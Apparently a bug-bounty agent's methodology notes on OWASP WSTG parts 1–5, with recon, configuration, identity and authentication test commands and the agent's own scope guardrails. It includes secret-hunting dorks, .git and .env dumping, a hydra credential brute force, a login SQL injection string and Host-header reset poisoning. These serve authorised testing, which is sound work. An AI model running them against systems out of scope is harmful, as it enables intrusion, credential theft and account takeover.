# OWASP WSTG — parts 1–13 (+ Cloudflare internals, pipeline automation)

> Paraphrased source notes distilled 2026-12-15 from https://3bdo-fathi.github.io (mirror: `knowledge/3bdo-fathi/`). Part of skill `bb-hunt-methodology`; the Floor (`SYSTEM-PROMPT.md §1`) outranks every line here, and `SKILL.md §4` lists the standing overrides. Each `## Bucket summary` ends with the **floor flags** for this file — those items are reference-only. Techniques are leads for hypotheses, never evidence; prove on-target and pass the 8-gate.

## OWASP WSTG: Part 1 - Introduction & Testing Methodology
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-1-introduction-and-methodology/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-1-introduction-and-methodology.md
relevance: reference-only
### Topics (complete)
- Key takeaways — WSTG = how-to-test guide (not a standard); stable test IDs; test across SDLC; tools never find everything; authorised scope only.
- What WSTG is (and isn't) — Top 10 (risk awareness) vs ASVS (requirements) vs WSTG (how to test) vs MASTG (mobile) vs Cheat Sheets (fixes); combine them.
- Principles of testing — no silver bullet, strategic not patch-and-penetrate, SDLC, test early/often, automate, understand scope, attacker mindset, use source, document.
- Testing techniques — manual inspection, threat modelling (STRIDE), source code review (SAST), penetration testing; strengths/weaknesses table.
- Black/gray/white box — what the tester holds in each; most pro web tests are gray box (role accounts + docs).
- Passive vs active testing — passive = browse every page (Chrome network log → HAR, no intercepting proxy — Floor §1.7) and log every request/param/cookie/header; active = crafted input across the 11 test categories.
- Web Security Testing Framework (SDLC) — 5 phases: pre-dev, definition/design, development, deployment, maintenance (loops back on changes); also PTES, PCI DSS pentest guidance, NIST SP 800-115, OSSTMM.
- How tests are identified — `WSTG-<CAT>-<NN>`; cite with version `WSTG-v42-INPV-05` because numbering shifts between releases.
- The 12 categories — INFO 10, CONF 11, IDNT 5, ATHN 10, ATHZ 4, SESS 9, INPV 19, ERRH 2, CRYP 4, BUSL 9, CLNT 13, APIT 1; order mirrors an engagement.
- Practice lab — proxy (Burp/ZAP) + dedicated proxied browser profile with CA; docker labs; CLI toolset; online labs.
- Reporting — WSTG v4.2 report structure + per-finding template; CVSS 3.1 or OWASP Risk Rating (likelihood x impact), applied consistently.
- How to use the series / tooling, books, labs / references.
### Techniques, checks & commands
- Lab targets (local only): `docker run -d -p 3000:3000 bkimminich/juice-shop` · `docker run -d -p 8080:80 vulnerables/web-dvwa` · `docker run -d -p 8081:8080 -p 9090:9090 webgoat/webgoat`; also crAPI (API) and DVGA (GraphQL).
- CLI kit: `nmap curl whatweb nikto sqlmap ffuf gobuster sslscan testssl.sh`; recon add-ons amass, subfinder, httpx; injection commix, tplmap, nuclei, PayloadsAllTheThings; OAST Burp Collaborator / interact.sh; API Postman, Burp InQL, Hoppscotch.
- Passive-first rule: before any active test, walk the whole app in Chrome with capture on and record every request, parameter, cookie and response header (maps to our AUTH-CRAWL / §9.1 collect-everything — done via Chrome's network log, no intercepting proxy (Floor §1.7)).
- Report structure: intro (version control, ToC, team, scope, limitations = what was NOT tested and why, timeline, disclaimer) → exec summary (business risk, posture, top fixes) → findings table + detail → appendices (methodology, tool output, full checklist).
- Finding template fields: Title · Reference (`WSTG-v42-<ID>`) · Severity (CVSS vector) · Affected (method + path + param) · Description · Impact (business-specific) · Steps to reproduce · Evidence (req/resp + screenshot) · Remediation · References. Note: our Floor uses a benign DOM marker / console.log, not the post's `alert(document.domain)` example.
- Tag every finding and every clean negative with its WSTG ID — gives a per-host coverage checklist (see wstg-checklist.md).
- Scanners are a starting point only; authorization, business logic and multi-step flows require manual testing.
### Maps to
- `methodology/cards/recon/pentesting-methodology.md`, `methodology/cards/vuln/web-vulnerabilities-methodology.md`; skills `report-writing`, `bb-doctrine-reporting`, `bb-methodology`; methodology/COVERAGE-MODEL.md (WSTG checklist as coverage axis).

## OWASP WSTG: Part 2 - Information Gathering
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-2-information-gathering/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-2-information-gathering.md
relevance: osint-recon
### Topics (complete)
- Key takeaways — recon quality bounds test quality; fingerprint every layer; look where devs forget (robots, sitemaps, comments, JS, maps); one IP = many apps; write the map down.
- Information-gathering workflow — INFO-01 → INFO-10 pipeline ending in an attack-surface map.
- WSTG-INFO-01 Search engine discovery — dorks, caches/archives, Shodan/Censys, GitHub/GitLab/Pastebin, waybackurls.
- WSTG-INFO-02 Fingerprint web server — banner grab, malformed-request behaviour, whatweb/nmap/nikto; fix = ServerTokens etc. + patching.
- WSTG-INFO-03 Webserver metafiles — robots.txt, sitemap(s), security.txt (RFC 9116), humans.txt, crossdomain.xml, meta tags, other /.well-known files.
- WSTG-INFO-04 Enumerate applications — non-standard paths, non-standard ports, virtual hosts (DNS, AXFR, crt.sh, Host-header fuzz, reverse IP).
- WSTG-INFO-05 Webpage content leakage — HTML comments, JS bundles (routes/keys/flags), source maps.
- WSTG-INFO-06 Entry points — GET/POST/JSON/XML/multipart params, hidden logic params, cookies, custom headers, response Set-Cookie/3xx/4xx/5xx; Attack Surface Detector.
- WSTG-INFO-07 Map execution paths — spidering (incl. AJAX spider), manual per-role walks, coverage tracking; path / data-flow / race coverage strategies.
- WSTG-INFO-08 Fingerprint framework (INFO-09 merged in v4.2) — header/cookie/HTML/file/extension/error signals; whatweb, wpscan, Wappalyzer.
- WSTG-INFO-10 Map architecture — CDN/WAF/LB/proxy/DB/third parties; origin-bypass consideration.
- Worked example — source map leak → recovered sources → hidden admin API; Uber source-map case.
- Hands-on practice, checklist table, references, further reading.
### Techniques, checks & commands
**INFO-01 passive OSINT**
- Dorks: `site:example.com` · `site:example.com -www` · `site:example.com inurl:admin | inurl:login` · `site:example.com ext:sql | ext:bak | ext:log | ext:env` · `site:example.com intitle:"index of"` · `site:example.com "error" | "warning" | "stack trace"` · `site:pastebin.com "example.com"` · `site:github.com "example.com" password | api_key | secret`.
- Archives: `waybackurls example.com | sort -u > wayback.txt` then `grep -Ei '\.(bak|old|sql|zip|env|config)$' wayback.txt` — removed-but-still-served files are the target. Also Bing/DDG, Shodan (banners), Censys (certs/hosts).
- Signal: indexed DB dump/backup, `.env` in a public repo, staging host leaking stack traces.
**INFO-02 server fingerprint**
- `curl -sI https://example.com` · `nc example.com 80 <<< $'HEAD / HTTP/1.0\r\n\r\n'` → read `Server`, `X-Powered-By`.
- Banner hidden/faked → malformed requests: `printf 'GET / HTTP/3.0\r\n\r\n' | nc example.com 80` · `printf 'GET /%%%% HTTP/1.1\r\nHost: example.com\r\n\r\n' | nc example.com 80`; compare status, error page body, header ORDER and capitalisation (Apache/nginx/IIS each distinct).
- Tools: `whatweb -a 3 URL` · `nmap -sV -p 80,443 --script http-headers,http-server-header HOST` · `nikto -h URL`.
- Hardening names (useful to recognise): Apache `ServerTokens Prod` / `ServerSignature Off`, nginx `server_tokens off;`, IIS `removeServerHeader`.
**INFO-03 metafiles**
- Loop: `for f in robots.txt sitemap.xml sitemap_index.xml .well-known/security.txt humans.txt crossdomain.xml; do curl -s "https://example.com/$f" | head -20; done`.
- robots `Disallow` = list of interesting paths (`/admin/`, `/backup/`, `/internal-api/`, `/old-admin/` → unauth legacy panel). `<meta name="generator">` leaks CMS+version. Missing security.txt = note.
- `/.well-known/openid-configuration` (IdP), `assetlinks.json` / `apple-app-site-association` (linked mobile apps → mobile surface).
**INFO-04 applications on the host**
- Paths: `ffuf -u https://example.com/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,204,301,302,401,403`; classic forgotten apps `/webmail/`, `/jenkins/`, `/phpmyadmin/`.
- Ports: `nmap -p- -sV --open HOST` · `nmap -sV -p 8000-9000 --script http-title HOST` (admin UIs on :8443, :10000).
- Vhosts: `host -t ns example.com` · `dig axfr example.com @ns1.example.com` · `curl -s "https://crt.sh/?q=%25.example.com&output=json" | jq -r '.[].name_value' | sort -u` · `ffuf -u https://example.com -H "Host: FUZZ.example.com" -w subdomains.txt -fs <default-size>`; reverse-IP + CT logs fastest. Check the DEFAULT vhost (bare IP / unknown Host) doesn't serve an internal app.
**INFO-05 page content**
- View-source every page for comments (creds, SQL, TODOs).
- JS: `curl -s URL | grep -oE 'src="[^"]+\.js"' | cut -d'"' -f2` · `grep -Eo '(api|v[0-9])/[A-Za-z0-9_/.-]+' main.js | sort -u` · `grep -Ei 'api[_-]?key|secret|token|password|aws_access' main.js`.
- Source map probe: `curl -sI https://example.com/static/js/main.js.map` (200 + application/json = leak). Finding: unrestricted Google Maps/Firebase key, internal hostnames, admin routes.
- Third-party keys: check restrictions (HTTP referrer / IP / API scope) — an unrestricted key is the finding, prove capability, never use it beyond proof.
**INFO-06 entry points**
- Per request record: URL + body params (form/JSON/XML/multipart), hidden fields, logic-looking params (`debug=true`, `role=user`, `price=62.50`, `isAdmin=false`), cookies incl. custom ones (e.g. `trustedIP=10.0.0.5`), custom request headers read by the app (`X-Forwarded-For`, `X-Api-Version`, `Authorization`), and responses (`Set-Cookie`, 3xx `Location`, 4xx/5xx messages).
- Client-supplied price/role/debug values = immediate hypotheses for BUSL / mass-assignment. Gray box: OWASP Attack Surface Detector enumerates endpoints+params from source.
**INFO-07 execution paths**
- Burp crawler / ZAP spider + AJAX spider for JS apps; manual per-role walks noting request order and state dependencies; coverage sheet (route × role × tested?).
- Coverage strategies: path, data-flow, race (concurrent instances on the same data).
**INFO-08 framework fingerprint**
- Headers: `X-Powered-By: Express`, `X-AspNet-Version: 4.0.30319`, `X-Generator: Drupal 9`. Cookies: `laravel_session`, `JSESSIONID`, `ASP.NET_SessionId`, `PHPSESSID`, `csrftoken` (Django), `wp-settings-*`. HTML: generator meta, `/wp-content/`, `/_next/`. Files: `/wp-login.php`, `/administrator/` (Joomla), `/CHANGELOG.txt`, `/readme.html`. Extensions `.php .aspx .jsp .do`. Default 404/500 pages.
- `whatweb URL` · `wpscan --url URL --enumerate vp,vt,u` · Wappalyzer.
**INFO-10 architecture**
- CDN/WAF signals: resolves to Cloudflare/Akamai/CloudFront; headers `cf-ray`, `x-amz-cf-id`, `x-cache`, `Via`, `X-Varnish`; LB cookies `AWSALB`, `BIGipServer`.
- `wafw00f URL`; benign WAF probe `curl -sI "https://example.com/?q=<script>alert(1)</script>"` (block page = WAF; prefer a non-executing marker string in our runs).
- Varying response times/headers on repeats → multiple backends behind an LB. Note third parties (payments, analytics, SSO, buckets).
- Decision: WAF present → consider whether origin is reachable directly by IP (origin must only accept CDN ranges).
**Worked chain (source map → admin API)**
- `curl -sI .../main.4f2a.js.map` → 200 `application/json`. Rebuild: `npx source-map-explorer main.js main.js.map`, or python: load map JSON, zip `sources` with `sourcesContent`, write each to `recovered/<path>`.
- Mine: `grep -rEn "/api/(admin|internal|v[0-9])" recovered/ | sort -u` · `grep -rEin "api[_-]?key|secret|token|firebase|password" recovered/` → hidden endpoint (e.g. `/api/internal/admin/users`) feeds ATHZ tests.
### Maps to
- `methodology/cards/recon/external-recon-methodology.md`, `methodology/cards/recon/github-leaked-secrets.md`, `methodology/cards/recon/fuzzing.md`, `methodology/cards/recon/wide-source-code-search.md`, `methodology/cards/tech/uncovering-cloudflare.md`, `methodology/cards/tech/wordpress.md`, `methodology/cards/tech/joomla.md`, `methodology/cards/vuln/sensitive-information-exfiltration.md`; skills `web2-recon`, `bb-doctrine-recon`, `info-and-document-disclosure`, `web-fuzzing`, `subdomain`; methodology/RECON.md, AUTH-CRAWL.md.

## OWASP WSTG: Part 3 - Configuration and Deployment Management
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-3-configuration-and-deployment-management/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-3-configuration-and-deployment-management.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — defaults dangerous; forgotten files get found; restrict methods + method-independent authz; HSTS/DNS/cloud storage are app security; fixes are mostly config (CIS, pipeline checks).
- Where config issues live — DNS → edge (TLS/HSTS/methods) → web server → app files → cloud storage / cross-domain policy diagram.
- WSTG-CONF-01 Network infrastructure config — known CVEs for fingerprinted versions, exposed infra admin tools.
- WSTG-CONF-02 Application platform config — sample/default files, debug modes, config comments, logging review (gray box).
- WSTG-CONF-03 File extension handling — non-executed extensions leaking source/data; extension forced browsing; upload processing of such extensions.
- WSTG-CONF-04 Old/backup/unreferenced files — name inference, clues in content/JS, wordlists, archives, VCS metadata (.git/.env).
- WSTG-CONF-05 Admin interfaces — path guessing, source/JS refs, hidden-field/param tampering, alt admin ports, docs/routing.
- WSTG-CONF-06 HTTP methods — discovery, PUT upload, verb-based authz bypass, XST/TRACE, method override.
- WSTG-CONF-07 HSTS — header presence and parameters, preload list.
- WSTG-CONF-08 RIA cross-domain policy — crossdomain.xml / clientaccesspolicy.xml wildcard.
- WSTG-CONF-09 File permissions — gray-box server-side permission review (find/namei/AccessChk).
- WSTG-CONF-10 Subdomain takeover — dangling CNAME/NS, provider fingerprints, tools.
- WSTG-CONF-11 Cloud storage — locating S3/Azure Blob/GCS buckets, anonymous list/read/write, "any authenticated AWS user" ACL.
- Worked example — exposed .git → git-dumper → secrets from history; nginx/Apache dotfile deny rules; Capital One 2019 (WAF SSRF → metadata → S3).
- Hands-on practice (Host header labs, Juice Shop, local PUT/TRACE lab, gitls/DotGit), checklist, references, tooling.
### Techniques, checks & commands
**CONF-01 infra**
- `nmap -sV --script vulners -p 80,443,8080,8443 HOST` · `searchsploit apache 2.4.49` · `nuclei -u URL -t cves/`. Version matches are leads: back-ported patches cause FPs, hidden banners cause FNs — confirm before reporting (our `unreached` disposition).
- Infra admin consoles: Tomcat `/manager/html`, JBoss/WildFly consoles, WebLogic, cPanel/Plesk, phpMyAdmin, Jenkins, Kibana, Grafana. Example: Apache 2.4.49 traversal CVE-2021-41773; Tomcat manager default creds (default-cred login is an operator decision under scope rules).
**CONF-02 platform defaults/debug**
- Probe `/examples/`, `/docs/`, `/manual/`, `/server-status`, `/server-info`, `/phpinfo.php`, `/test.php`, IIS `iisstart.htm`, Tomcat examples. `nikto -h URL`; `curl -s URL/server-status | head`; `curl -s URL/phpinfo.php | grep -i "PHP Version"`.
- Debug surfaces: Django/Laravel debug pages (`DEBUG = True` dumps settings/env), ASP.NET detailed errors, Spring `/actuator/env` + `/actuator/heapdump`, Symfony `/_profiler`.
- Gray-box logging review: auth events, access-control failures, input-validation failures must be logged; passwords/session tokens/full PANs must NOT; log storage, rotation, readers, review cadence.
**CONF-03 extensions**
- `ffuf -u URL/FUZZ -w words.txt -e .inc,.bak,.old,.txt,.config,.sql,.log,.zip,.tar.gz,.asa,.java,.py`. Signal: `config.inc` etc. returned as plain text with DB creds (e.g. `mysql_connect("127.0.0.1","root",...)`). Also PDFs/docx with internal content.
- Cross-check uploads: can an upload with one of these extensions be stored and processed (→ BUSL-08/09, file-upload).
**CONF-04 backups/unreferenced**
- Name inference from a known file `login.php`: `login.php.bak`, `.old`, `login.php~`, `.login.php.swp`, `login_old.php`, `Copy of login.php`, `login.php.save`.
- Content clues: commented-out links (`<!-- <a href="uploadfile.jsp">... -->`), JS gated menus (`if (adminUser) menu.add(... "/admin/useradmin.jsp")`) → hidden routes to request directly.
- Whole-site archives `site.zip`, `www.tar.gz`, `backup.sql`; `curl -s URL/.git/HEAD` (signal `ref: refs/heads/main`); `curl -s URL/.env | head -3`; `ffuf ... -w seclists/Discovery/Web-Content/raft-medium-files.txt -mc 200`.
**CONF-05 admin interfaces**
- Paths `/admin /administrator /admin.php /manage /console /cms /backend /wp-admin /phpmyadmin`; alt ports Tomcat 8080, WebLogic 7001, cPanel 2083.
- Tamper `<input type="hidden" name="admin" value="no">` → `yes`; try `?admin=true`, `role=admin` and watch for new UI/functions.
**CONF-06 methods**
- `nmap -p 443 --script http-methods --script-args http-methods.url-path='/index.php' HOST` · `curl -si -X OPTIONS URL | grep -i allow` — OPTIONS can lie; test each verb.
- PUT: `curl -si -X PUT URL/test.html -d '<p>PUT is enabled</p>'` then GET it (floor: harmless marker file on scoped host, note for cleanup).
- Verb authz bypass loop: `for m in GET POST HEAD PUT PATCH OPTIONS FOO; do curl -s -o /dev/null -w '%{http_code}\n' -X $m URL/admin/; done` — includes an invalid verb `FOO` (DELETE is never sent; record it as reachable-but-unfired from OPTIONS/Allow or 405-vs-403, Floor §1.4).
- XST: TRACE echoes request incl. cookies (historic HttpOnly theft with XSS; browsers now block) — report only as hardening. Method override: `X-HTTP-Method-Override: PUT` header or `_method=PUT` body param on POST (DELETE is never sent; record it as reachable-but-unfired from OPTIONS/Allow or 405-vs-403, Floor §1.4).
**CONF-07 HSTS**
- `curl -s -D- -o /dev/null URL | grep -i strict-transport-security`; good = `max-age=31536000; includeSubDomains; preload`. Check max-age ≥ ~6 months, includeSubDomains, header only over HTTPS, HTTP→HTTPS redirect, hstspreload.org listing. (Missing HSTS alone is usually informational / OOS in BB programs.)
**CONF-08 cross-domain policy**
- `curl -s URL/crossdomain.xml` · `curl -s URL/clientaccesspolicy.xml`; finding = `<allow-access-from domain="*" />` (any site reads authed data via Flash/Silverlight); legacy — modern equivalent is CORS (CLNT-07).
**CONF-09 file permissions (gray box, server-side)**
- `find /var/www -perm -o+w -ls` · `namei -l /var/www/app/config/database.yml` · `find /var/www -user www-data -type f -perm -u+w`; Windows: AccessChk, AccessEnum. Least privilege: code read-only to web user, upload dirs non-executable.
**CONF-10 subdomain takeover**
- `amass enum -passive -d example.com -o subs.txt` · `subfinder -d example.com >> subs.txt` · `dig CNAME shop.example.com +short` · `dig shop.example.com` (NXDOMAIN target = candidate) · `subjack -w subs.txt -t 50 -ssl` · `nuclei -l subs.txt -t takeovers/`.
- Body signatures: "There isn't a GitHub Pages site here", "NoSuchBucket", "No such app"; can-i-take-over-xyz; NS takeover = full zone control (rarer, higher severity). Fix ordering: delete DNS record before the resource.
**CONF-11 cloud storage**
- Find bucket URLs in HTML/JS/API/DNS: `https://<b>.s3.amazonaws.com/`, `https://s3.<region>.amazonaws.com/<b>/`, `https://<acct>.blob.core.windows.net/`, `https://storage.googleapis.com/<b>/`.
- Anonymous list: `curl -s https://<b>.s3.amazonaws.com/` · `aws s3 ls s3://<b> --no-sign-request`. Write test only with explicit permission: `aws s3 cp proof.txt s3://<b>/proof.txt --no-sign-request` (benign marker; floor: no overwrite of real objects).
- Re-test with ANY authenticated AWS account (own, unrelated): legacy ACL "Authenticated Users" = every AWS customer.
- Impact shapes: listing of customer invoices (stop at one redacted record); writable bucket serving app JS = stored XSS/supply-chain for every user.
- Auditing tools (own-cloud/gray box): AWS Config, Azure Policy, Prowler, ScoutSuite.
**Worked example (.git)**
- `curl -s URL/.git/HEAD` → `git-dumper URL/.git/ ./loot` → `git log --oneline` → `trufflehog git file://./loot --only-verified` · `git log -p -- config/database.yml | grep -iE 'password|secret|key'` (history holds "removed" secrets). Report secrets, never use them.
- Fix refs: nginx `location ~ /\.(git|svn|hg|env|aws)(/|$) { deny all; return 404; }`; Apache `<DirectoryMatch "/\.(git|svn|hg)"> Require all denied`.
- Capital One 2019: WAF SSRF → IMDS creds → S3 (~100M records) — chain CONF-11 + INPV-19 + over-permissive IAM.
### Maps to
- `methodology/cards/tech/pentesting-web.md`, `methodology/cards/tech/git.md`, `methodology/cards/tech/put-method-webdav.md`, `methodology/cards/vuln/403-and-401-bypasses.md`, `methodology/cards/vuln/domain-subdomain-takeover.md`, `methodology/cards/tech/spring-actuators.md`, `methodology/cards/tech/debug-and-admin-endpoints.md`, `methodology/cards/tech/tomcat.md`, `methodology/cards/tech/jboss.md`, `methodology/cards/tech/symphony.md`, `methodology/cards/vuln/special-http-headers.md`, `methodology/cards/vuln/cloud-ssrf.md`, `methodology/cards/recon/fuzzing.md`; skills `cloud-misconfig`, `subdomain`, `web-fuzzing`, `info-and-document-disclosure`, `tech-java-jvm`.

## OWASP WSTG: Part 4 - Identity Management
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-4-identity-management/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-4-identity-management.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — map roles before authz testing; registration/provisioning are privileged ops; any response delta leaks users; predictable usernames; uniform responses + rate limit.
- Identity life cycle — roles → self-registration / admin provisioning → accounts → enumeration & username policy → authentication.
- WSTG-IDNT-01 Role definitions — discover roles, build permission matrix, try role switching via client values, review granularity; Autorize/AuthMatrix/ZAP ACT.
- WSTG-IDNT-02 Registration process — open vs invite, verification strength, multi-account/bot abuse, email variations, privileged-role mass assignment, re-registering an existing identity.
- WSTG-IDNT-03 Account provisioning — who can create/approve/de-provision whom; lower-priv replay.
- WSTG-IDNT-04 Account enumeration & guessable accounts — 3-attempt comparison, signal table (message/status/redirect/length/timing/URI probing), every username-taking endpoint, ffuf.
- WSTG-IDNT-05 Weak/unenforced username policy — predictable formats, candidate generation.
- Worked example — vulnerable Express login (distinct message + skipped bcrypt) → timing enumeration → fix with dummy hash; same discipline for register/reset.
- Hands-on practice, checklist, references.
### Techniques, checks & commands
**IDNT-01 roles**
- Sources of role info: docs, per-user menu differences, registration form, cookies/tokens (`role=user`, JWT `"role":"admin"`), API responses.
- Permission matrix (functions × roles {anonymous, customer, support, admin} with expected yes/no) = the oracle for every ATHZ test; persist it in the engagement coverage model.
- Role switching: change role values in cookies, hidden fields, bodies, JWT claims; server accepting = finding. Check granularity (monolithic admin vs split duties).
- Tools: Burp Autorize, AuthMatrix, ZAP Access Control Testing — replay each request with every role's session and diff (as a desk replay of captured Chrome HARs; no intercepting proxy — Floor §1.7).
**IDNT-02 registration**
- Questions: open vs invite/approval; verification strength vs risk (email link / phone OTP / document); rate limit/CAPTCHA on bulk sign-up; email variants `user+1@gmail.com`, `User@Gmail.com`.
- Mass assignment on signup: `{"email":"...","password":"...","role":"admin","isVerified":true}` — accepted extra fields = finding.
- Re-register an existing identity with case changes / Unicode look-alikes → possible takeover (use own B account as the victim).
**IDNT-03 provisioning**
- Can admin create admin without second approver; can a lower role (team manager) provision accounts above its own privileges; is there approval before activation; can a user de-provision accounts outside its control (incl. higher roles); replay provisioning request with lower-priv session → must fail. Rule: a user can only grant what it holds.
**IDNT-04 enumeration**
- Baseline triplet: valid user + right pw, valid user + wrong pw, non-existent user; diff message ("The password is incorrect." vs "No account with this email."), status (200/403, 401/404), redirect (`/login?error=1` vs `?error=2`), page title/length (one extra space or hidden field), timing (hash only computed for real users), URI probing (`/~alice/` 403 vs `/~nobody/` 404).
- Check every identifier sink: login, registration ("already taken"), password reset ("we sent a link" vs "unknown email"), APIs.
- `ffuf -u URL/api/login -X POST -H 'Content-Type: application/json' -d '{"email":"FUZZ","password":"WrongPass123!"}' -w emails.txt -mc all -o out.json` then sort by time/size. Floor: prove with own valid account vs a random address; no mass enumeration of real users.
- Timing PoC: `curl -s -o /dev/null -w '%{time_total}s code=%{http_code}\n' URL/login -d "email=$e&password=x"` — e.g. 0.084s/401 (exists, bcrypt ran) vs 0.003s/404 (no user).
- Severity: alone Low/Medium; value is as the first link in spray/stuffing chains.
**IDNT-05 username policy**
- Formats: `jbloggs`, `emp10234`, sequential customer numbers, `firstname.lastname@corp` (from LinkedIn). Generate: `awk '{print tolower(substr($1,1,1) $2)}' names.txt > candidates.txt`; confirm with IDNT-04 oracle.
**Fix pattern (to recognise in code review)**
- Vulnerable: early `return 404 'No account'` before `bcrypt.compareSync`. Fixed: always `bcrypt.compare(pw, user ? user.hash : DUMMY_HASH)`, single 401 "Invalid email or password".
### Maps to
- `methodology/cards/vuln/registration-vulnerabilities.md`, `methodology/cards/vuln/timing-attacks.md`, `methodology/cards/vuln/mass-assignment-cwe-915.md`, `methodology/cards/vuln/idor.md`, `methodology/cards/vuln/web-api-pentesting.md`, `methodology/cards/vuln/reset-password.md`, `methodology/cards/tech/apache.md`; skills `ato`, `idor`, `api-misconfig`, `timing-attacks`, `rate-limit-bypass`.

## OWASP WSTG: Part 5 - Authentication
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-5-authentication/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-5-authentication.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — HTTPS for all credential traffic; defaults still work; rate-limit every auth step; reset is an auth mechanism; weakest channel wins.
- Tests at a glance — ATHN-01…10 life-cycle questions.
- WSTG-ATHN-01 Credentials over encrypted channel — login page + form action + signup/reset/change + remember-me tokens/API keys over HTTPS.
- WSTG-ATHN-02 Default credentials — product defaults, predictable initial passwords, seeded accounts (gray box).
- WSTG-ATHN-03 Weak lock-out — threshold, coverage of OTP/security answers, unlock method, lockout-DoS, per-account vs per-IP, CAPTCHA bypass; unlock-mechanism ranking.
- WSTG-ATHN-04 Bypassing authentication schema — forced browsing, parameter modification, session ID prediction, SQLi login, JWT alg:none/weak secret.
- WSTG-ATHN-05 Remember-me — credential-bearing cookies, expiry/rotation/revocation, cookie flags.
- WSTG-ATHN-06 Browser cache — Cache-Control on sensitive pages, Back-button after logout, credentials in URLs.
- WSTG-ATHN-07 Weak password policy — what weak passwords get through; NIST SP 800-63B breached-password blocking.
- WSTG-ATHN-08 Security questions — guessable/OSINT-able answers, self-made weak questions, brute-forcible answer attempts.
- WSTG-ATHN-09 Password change/reset — enumeration, token quality/expiry/single-use, Host-header poisoning, Referer leakage, change without current pw, CSRF, IDOR.
- WSTG-ATHN-10 Alternative channels — mobile/API/legacy/IVR/partner SSO compared against primary policy.
- Worked example — Flask reset link built from `request.host` → Host / X-Forwarded-Host poisoning; fix BASE_URL + nginx `return 421`.
- Hands-on practice, checklist, references.
### Techniques, checks & commands
**ATHN-01 transport**
- `curl -s URL/login | grep -iE 'action=|http://'` (HTTPS page posting to http://) · `curl -si http://example.com/login -d 'user=test&pass=test' | head -5` (accepts creds over plain HTTP without redirect).
**ATHN-02 defaults**
- Product defaults for fingerprinted stack: Tomcat `tomcat:tomcat`, Grafana `admin:admin`, Jenkins, phpMyAdmin, appliances, DBs. `hydra -L defaults_user.txt -P defaults_pass.txt HOST http-post-form "/login:username=^USER^&password=^PASS^:Invalid"` — small vendor list only, authorised, operator-fired.
- Predictable initial passwords (`Welcome1`, `Changeme123`, username, company name, `username+123`): register/provision several test accounts and look for the pattern.
**ATHN-03 lockout**
- Measure: attempts until lock; whether the counter also covers 2FA/OTP, security answers, reset tokens; unlock method (weakest→strongest: time auto-unlock, self-service email, admin, admin+positive ID); can an attacker lock others out (DoS — note, don't execute on real users); per-account vs per-IP (per-IP only → IP rotation; per-account only → mass lockout); CAPTCHA presence and server-side enforcement / token reuse.
**ATHN-04 auth bypass**
- Forced browsing: request `/dashboard`, `/admin/home` logged-out — page renders = auth enforced only by redirect.
- Flip client flags in cookies/params: `authenticated=no→yes`, `isAdmin=0→1`, `loggedIn=false→true` (e.g. `Cookie: SESSION=abc; authenticated=no`).
- Sequential/guessable session IDs (SESS-01); login SQLi `' OR '1'='1' -- `; JWT `alg:none` / weak HMAC secret (jwt_tool).
**ATHN-05 remember-me**
- Decode the remember-me cookie: `echo 'dXNlcjpQQHNzdzByZA==' | base64 -d` → `user:P@ssw0rd` = finding. Check expiry/rotation, revocation on logout and password change, Secure/HttpOnly/SameSite.
**ATHN-06 browser cache**
- `curl -sI URL/account/statement | grep -iE 'cache-control|pragma|expires'` — want `Cache-Control: no-store`; logout then Back button re-renders account page = finding; credentials/sensitive data in URLs land in history/logs. (Low/informational in most BB programs.)
**ATHN-07 password policy**
- Try `123456`, `password`, single char, username, site name, rockyou/SecLists top entries; check breached-password blocking (HIBP Pwned Passwords k-anonymity) per NIST 800-63B (min 8–12, long passphrases, no forced rotation/composition).
**ATHN-08 security questions**
- Pre-set answers with tiny answer spaces (favourite colour ~12 values) or OSINT-able (maiden name, first school); user-written trivial questions; no attempt limit on answers → brute. Answers should be hashed + rate-limited.
**ATHN-09 reset/change**
- Reset: enumeration delta; token length/randomness (short number, timestamp, weak encoding), expiry, single-use; Host-header poisoning `POST /forgot-password` with `Host: attacker` (also `X-Forwarded-Host`) → mailed link host = attacker; token leaks in Referer from reset page to third parties; token valid after use.
- Change: requires current password? CSRF-protected? `user`/`id` param swap changes another user's password (IDOR).
**ATHN-10 alternative channels**
- Map primary policy (lockout/MFA/password rules) then enumerate other channels: mobile app endpoints (proxy/decompile), `api.`, `m.`, `legacy.`, admin portals, partner SSO, IVR.
- Lockout parity loop on API with test account: `for i in $(seq 1 20); do curl -s -o /dev/null -w '%{http_code}\n' https://api.example.com/v1/login -H 'Content-Type: application/json' -d '{"email":"testacct@example.com","password":"wrong'$i'"}'; done` — no 429/lock while web locks = finding; also mobile endpoint skipping 2FA, legacy portal accepting retired creds.
**Host-header reset poisoning fix markers**
- Fixed apps: absolute URLs from config `BASE_URL`, `secrets.token_urlsafe(32)` w/ 15-min TTL, nginx `if ($host != app.corp.com) { return 421; }`. Same bug class enables cache poisoning (INPV-17).
### Maps to
- `methodology/cards/vuln/login-bypass.md`, `methodology/cards/vuln/sql-login-bypass.md`, `methodology/cards/vuln/rate-limit-bypass.md`, `methodology/cards/vuln/captcha-bypass.md`, `methodology/cards/vuln/2fa-bypass.md`, `methodology/cards/vuln/reset-password.md`, `methodology/cards/vuln/hacking-with-cookies.md`, `methodology/cards/vuln/hacking-jwt-json-web-tokens.md`, `methodology/cards/vuln/account-takeover.md`, `methodology/cards/vuln/csrf-cross-site-request-forgery.md`, `methodology/cards/vuln/special-http-headers.md`; skills `ato`, `auth-bypass`, `mfa-bypass`, `rate-limit-bypass`, `jwt`, `captcha-bypass`.

## OWASP WSTG: Part 6 - Authorization
source: https://3bdo-fathi.github.io/posts/owasp-wstg-part-6-authorization/  ·  file: knowledge/3bdo-fathi/owasp-wstg/owasp-wstg-part-6-authorization.md
relevance: web-bb-core
### Topics (complete)
